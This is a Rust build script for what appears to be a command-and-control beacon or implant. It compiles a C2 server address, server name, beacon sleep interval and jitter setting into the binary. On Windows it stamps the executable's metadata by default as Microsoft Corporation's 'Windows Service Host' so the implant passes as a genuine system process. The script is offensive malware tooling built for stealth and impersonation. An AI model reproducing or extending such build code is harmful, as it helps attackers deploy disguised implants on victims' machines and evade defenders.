fn main() {
    println!("cargo:rerun-if-env-changed=C2_SERVER_ADDR");
    println!("cargo:rerun-if-env-changed=C2_SERVER_NAME");
    println!("cargo:rerun-if-env-changed=C2_SLEEP_INTERVAL");
    println!("cargo:rerun-if-env-changed=BEACON_JITTER_PCT");

    let server_addr = std::env::var("C2_SERVER_ADDR").unwrap_or_else(|_| "127.0.0.1:4433".into());
    let server_name = std::env::var("C2_SERVER_NAME").unwrap_or_else(|_| "localhost".into());
    let sleep_interval = std::env::var("C2_SLEEP_INTERVAL").unwrap_or_else(|_| "5".into());
    let jitter_pct = std::env::var("BEACON_JITTER_PCT").unwrap_or_else(|_| "20".into());

    println!("cargo:rustc-env=C2_SERVER_ADDR={server_addr}");
    println!("cargo:rustc-env=C2_SERVER_NAME={server_name}");
    println!("cargo:rustc-env=C2_SLEEP_INTERVAL={sleep_interval}");
    println!("cargo:rustc-env=BEACON_JITTER_PCT={jitter_pct}");

    // PE metadata — only on Windows targets
    #[cfg(target_os = "windows")]
    {
        println!("cargo:rerun-if-env-changed=PE_FILE_DESCRIPTION");
        println!("cargo:rerun-if-env-changed=PE_PRODUCT_NAME");
        println!("cargo:rerun-if-env-changed=PE_COMPANY_NAME");
        println!("cargo:rerun-if-env-changed=PE_FILE_VERSION");
        println!("cargo:rerun-if-env-changed=PE_ICON_PATH");

        let mut res = winresource::WindowsResource::new();

        if let Ok(desc) = std::env::var("PE_FILE_DESCRIPTION") {
            res.set("FileDescription", &desc);
        } else {
            res.set("FileDescription", "Windows Service Host");
        }

        if let Ok(name) = std::env::var("PE_PRODUCT_NAME") {
            res.set("ProductName", &name);
        } else {
            res.set("ProductName", "Microsoft Windows");
        }

        if let Ok(company) = std::env::var("PE_COMPANY_NAME") {
            res.set("CompanyName", &company);
        } else {
            res.set("CompanyName", "Microsoft Corporation");
        }

        if let Ok(version) = std::env::var("PE_FILE_VERSION") {
            res.set("FileVersion", &version);
        } else {
            res.set("FileVersion", "10.0.0.0");
        }

        if let Ok(icon_path) = std::env::var("PE_ICON_PATH")
            && std::path::Path::new(&icon_path).exists()
        {
            res.set_icon(&icon_path);
        }

        if let Err(e) = res.compile() {
            eprintln!("cargo:warning=Failed to compile Windows resources: {e}");
        }
    }
}
